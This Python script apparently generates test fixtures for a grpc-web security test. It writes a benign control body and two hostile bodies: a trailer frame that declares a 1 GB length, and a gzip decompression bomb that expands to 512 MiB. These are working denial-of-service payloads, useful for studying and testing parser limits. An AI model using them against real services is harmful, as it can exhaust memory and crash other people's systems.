#!/usr/bin/env python3
# Builds the two synthetic static response bodies used by the static/cached-origin chain arm.
#   d14.bin   : 14-byte grpc-web body (valid 4-byte message frame + trailer frame declaring 1,000,000,000 B)
#   e518k.bin : ~518 KiB grpc-web body (valid message frame + gzip trailer frame expanding to 512 MiB)
# Synthetic zero/constant bytes only; no third-party content.
import gzip
import struct
import sys

outdir = sys.argv[1] if len(sys.argv) > 1 else "."


def message_frame(payload):
    return bytes([0]) + struct.pack(">I", len(payload)) + payload


def trailer_frame(payload, compressed):
    return bytes([0x80 | (1 if compressed else 0)]) + struct.pack(">I", len(payload)) + payload


def trailer_header(length):
    return bytes([0x80]) + struct.pack(">I", length)


benign_payload = bytes([0x11, 0x22, 0x33, 0x44])

d_body = message_frame(benign_payload) + trailer_header(1_000_000_000)
with open("%s/d14.bin" % outdir, "wb") as handle:
    handle.write(d_body)

compressed = gzip.compress(bytes(512 * 1024 * 1024), compresslevel=1, mtime=0)
e_body = message_frame(benign_payload) + trailer_frame(compressed, compressed=True)
with open("%s/e518k.bin" % outdir, "wb") as handle:
    handle.write(e_body)

comm = message_frame(benign_payload) + trailer_frame(b"grpc-status: 0\r\nx-legit: yes\r\n", compressed=False)
with open("%s/a_benign.bin" % outdir, "wb") as handle:
    handle.write(comm)

print("PAYLOADS|d14.bin=%d|e518k.bin=%d|a_benign.bin=%d" % (len(d_body), len(e_body), len(comm)))
